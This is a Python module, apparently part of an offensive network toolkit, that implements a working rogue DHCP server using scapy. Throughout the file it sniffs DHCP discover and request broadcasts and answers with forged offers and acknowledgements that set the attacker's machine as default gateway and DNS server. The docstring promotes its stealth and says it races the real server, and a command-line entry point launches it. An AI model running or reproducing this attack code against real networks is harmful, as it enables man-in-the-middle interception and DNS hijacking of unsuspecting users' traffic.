"""Rogue DHCP server — hijack default gateway via fake DHCP offers."""

from __future__ import annotations

import asyncio
import random
import time
from typing import Dict, Optional, TYPE_CHECKING

from rich.console import Console
from rich.live import Live
from rich.table import Table
from rich import box

if TYPE_CHECKING:
    from core.session import Session

console = Console()

DHCP_SERVER_PORT = 67
DHCP_CLIENT_PORT = 68
LEASE_TIME       = 43200  # 12 hours


class LeaseEntry:
    """A single DHCP lease entry."""
    def __init__(self, mac: str, ip: str) -> None:
        self.mac       = mac
        self.ip        = ip
        self.issued_at = time.time()
        self.hostname  = ""

    @property
    def age(self) -> str:
        delta = int(time.time() - self.issued_at)
        return f"{delta // 60}m {delta % 60}s"


class RogueDHCP:
    """
    Rogue DHCP server.

    Listens for DHCPDISCOVER broadcasts and races the legitimate server with
    DHCPOFFER packets that advertise the attacker as the default gateway and
    DNS server.

    Stealth advantage: no ARP poisoning required — victim updates its routing
    table naturally when its DHCP lease expires or when it first connects.

    Race condition mode: respond as fast as possible to win against the real
    DHCP server.

    Requires: scapy, root privileges, Linux preferred.
    """

    def __init__(self, session: "Session") -> None:
        self.session = session
        self._stop_event = asyncio.Event()
        self._leases: Dict[str, LeaseEntry] = {}
        self._ip_pool_start = 100
        self._ip_pool_end   = 200
        self._next_ip_suffix = self._ip_pool_start
        self._sniffer = None
        self._loop: Optional[asyncio.AbstractEventLoop] = None
        self._pkt_queue: asyncio.Queue = asyncio.Queue()

    async def start(self) -> None:
        """Start the rogue DHCP server. Runs until stop() is called."""
        from scapy.all import AsyncSniffer

        self._loop = asyncio.get_event_loop()
        if "rogue_dhcp" not in self.session.attacks_run:
            self.session.attacks_run.append("rogue_dhcp")

        subnet_base = self._derive_subnet_base()
        console.print(f"\n  [bold cyan]Rogue DHCP Server[/bold cyan]")
        console.print(f"  Attacker IP (gateway): [white]{self.session.attacker_ip}[/white]")
        console.print(f"  DNS server (attacker): [white]{self.session.attacker_ip}[/white]")
        console.print(f"  Subnet:                [white]{subnet_base}.0/24[/white]")
        console.print(f"  IP pool:               [white]{subnet_base}.{self._ip_pool_start}"
                      f" – {subnet_base}.{self._ip_pool_end}[/white]\n")

        bpf = "udp and (port 67 or port 68)"
        self._sniffer = AsyncSniffer(
            iface=self.session.iface or None,
            filter=bpf,
            prn=self._packet_callback,
            store=False,
        )
        self._sniffer.start()
        console.print("  [green]✓ Rogue DHCP sniffer running[/green]")
        console.print("  [dim]Waiting for DHCPDISCOVER broadcasts...\n[/dim]")

        try:
            while not self._stop_event.is_set():
                try:
                    pkt = await asyncio.wait_for(self._pkt_queue.get(), timeout=0.5)
                    await self._handle_dhcp(pkt)
                except asyncio.TimeoutError:
                    pass
        finally:
            if self._sniffer and self._sniffer.running:
                self._sniffer.stop()
            console.print("  [green]✓ Rogue DHCP server stopped[/green]")

    async def stop(self) -> None:
        """Stop the DHCP server."""
        self._stop_event.set()

    # ── DHCP Handling ──────────────────────────────────────────────────────

    def _packet_callback(self, pkt) -> None:
        """Called from Scapy's sniffer thread — push to asyncio queue."""
        if self._loop is None:
            return
        asyncio.run_coroutine_threadsafe(self._pkt_queue.put(pkt), self._loop)

    async def _handle_dhcp(self, pkt) -> None:
        """Dispatch DHCP packet by message type."""
        try:
            from scapy.all import DHCP, BOOTP
            if not pkt.haslayer(DHCP):
                return

            dhcp_options = {opt[0]: opt[1] for opt in pkt[DHCP].options if isinstance(opt, tuple)}
            msg_type = dhcp_options.get("message-type", 0)

            if msg_type == 1:   # DISCOVER
                await self._send_offer(pkt, dhcp_options)
            elif msg_type == 3: # REQUEST
                await self._send_ack(pkt, dhcp_options)
        except Exception as e:
            console.print(f"  [dim red]DHCP error: {e}[/dim red]")

    async def _send_offer(self, pkt, options: dict) -> None:
        """Send a DHCPOFFER in response to a DHCPDISCOVER."""
        loop = asyncio.get_event_loop()
        await loop.run_in_executor(None, self._build_and_send_offer, pkt)

    def _build_and_send_offer(self, pkt) -> None:
        """Build DHCPOFFER packet (runs in executor)."""
        try:
            from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, RandInt

            client_mac = pkt[Ether].src
            offered_ip = self._assign_ip(client_mac)
            s = self.session

            offer = (
                Ether(dst=client_mac, src=s.attacker_mac or "aa:bb:cc:dd:ee:ff")
                / IP(src=s.attacker_ip or "192.168.1.1", dst="255.255.255.255")
                / UDP(sport=DHCP_SERVER_PORT, dport=DHCP_CLIENT_PORT)
                / BOOTP(
                    op=2,
                    yiaddr=offered_ip,
                    siaddr=s.attacker_ip or "192.168.1.1",
                    chaddr=bytes.fromhex(client_mac.replace(":", "")),
                    xid=pkt[BOOTP].xid,
                )
                / DHCP(options=[
                    ("message-type", "offer"),
                    ("server_id",    s.attacker_ip or "192.168.1.1"),
                    ("lease_time",   LEASE_TIME),
                    ("subnet_mask",  "255.255.255.0"),
                    ("router",       s.attacker_ip or "192.168.1.1"),
                    ("name_server",  s.attacker_ip or "192.168.1.1"),
                    ("broadcast_address", self._derive_broadcast()),
                    "end",
                ])
            )
            sendp(offer, iface=s.iface, verbose=False)

            lease = LeaseEntry(client_mac, offered_ip)
            self._leases[client_mac] = lease
            self.session.stats.dhcp_offers_sent += 1
            console.print(
                f"  [bold green][DHCP OFFER][/bold green] "
                f"{client_mac} → {offered_ip} "
                f"(GW: {s.attacker_ip})"
            )
            self.session.log_event(f"DHCP offer: {client_mac} → {offered_ip}")
        except Exception as e:
            console.print(f"  [yellow]Offer build error: {e}[/yellow]")

    async def _send_ack(self, pkt, options: dict) -> None:
        """Send a DHCPACK to confirm an IP assignment."""
        loop = asyncio.get_event_loop()
        await loop.run_in_executor(None, self._build_and_send_ack, pkt, options)

    def _build_and_send_ack(self, pkt, options: dict) -> None:
        """Build DHCPACK packet (runs in executor)."""
        try:
            from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp

            client_mac = pkt[Ether].src
            s = self.session
            requested_ip = options.get("requested_addr", "")
            offered_ip = self._leases.get(client_mac, LeaseEntry(client_mac, requested_ip)).ip

            ack = (
                Ether(dst=client_mac, src=s.attacker_mac or "aa:bb:cc:dd:ee:ff")
                / IP(src=s.attacker_ip or "192.168.1.1", dst="255.255.255.255")
                / UDP(sport=DHCP_SERVER_PORT, dport=DHCP_CLIENT_PORT)
                / BOOTP(
                    op=2,
                    yiaddr=offered_ip,
                    siaddr=s.attacker_ip or "192.168.1.1",
                    chaddr=bytes.fromhex(client_mac.replace(":", "")),
                    xid=pkt[BOOTP].xid,
                )
                / DHCP(options=[
                    ("message-type", "ack"),
                    ("server_id",    s.attacker_ip or "192.168.1.1"),
                    ("lease_time",   LEASE_TIME),
                    ("subnet_mask",  "255.255.255.0"),
                    ("router",       s.attacker_ip or "192.168.1.1"),
                    ("name_server",  s.attacker_ip or "192.168.1.1"),
                    "end",
                ])
            )
            sendp(ack, iface=s.iface, verbose=False)
            console.print(
                f"  [bold green][DHCP ACK][/bold green] "
                f"{client_mac} confirmed {offered_ip}"
            )
        except Exception as e:
            console.print(f"  [yellow]ACK build error: {e}[/yellow]")

    # ── IP Pool ────────────────────────────────────────────────────────────

    def _assign_ip(self, mac: str) -> str:
        """Assign an IP from the pool; reuse if MAC already has a lease."""
        if mac in self._leases:
            return self._leases[mac].ip
        base = self._derive_subnet_base()
        ip = f"{base}.{self._next_ip_suffix}"
        self._next_ip_suffix = min(self._next_ip_suffix + 1, self._ip_pool_end)
        return ip

    def _derive_subnet_base(self) -> str:
        """Derive subnet base from attacker IP (e.g. 192.168.1.x → 192.168.1)."""
        ip = self.session.attacker_ip or "192.168.1.1"
        parts = ip.rsplit(".", 1)
        return parts[0] if len(parts) == 2 else "192.168.1"

    def _derive_broadcast(self) -> str:
        return self._derive_subnet_base() + ".255"

    # ── Lease Table ────────────────────────────────────────────────────────

    def print_lease_table(self) -> None:
        """Print a rich table of current DHCP leases."""
        table = Table(title="DHCP Lease Table", box=box.ROUNDED, header_style="bold cyan")
        table.add_column("MAC Address", style="dim")
        table.add_column("Offered IP", style="cyan")
        table.add_column("Age")
        for lease in self._leases.values():
            table.add_row(lease.mac, lease.ip, lease.age)
        console.print(table)


if __name__ == "__main__":
    import sys
    from core.session import new_session

    s = new_session()
    s.iface       = sys.argv[1] if len(sys.argv) > 1 else "eth0"
    s.attacker_ip = sys.argv[2] if len(sys.argv) > 2 else "192.168.1.200"

    dhcp = RogueDHCP(s)
    try:
        asyncio.run(dhcp.start())
    except KeyboardInterrupt:
        dhcp.print_lease_table()
        print("\nStopped.")
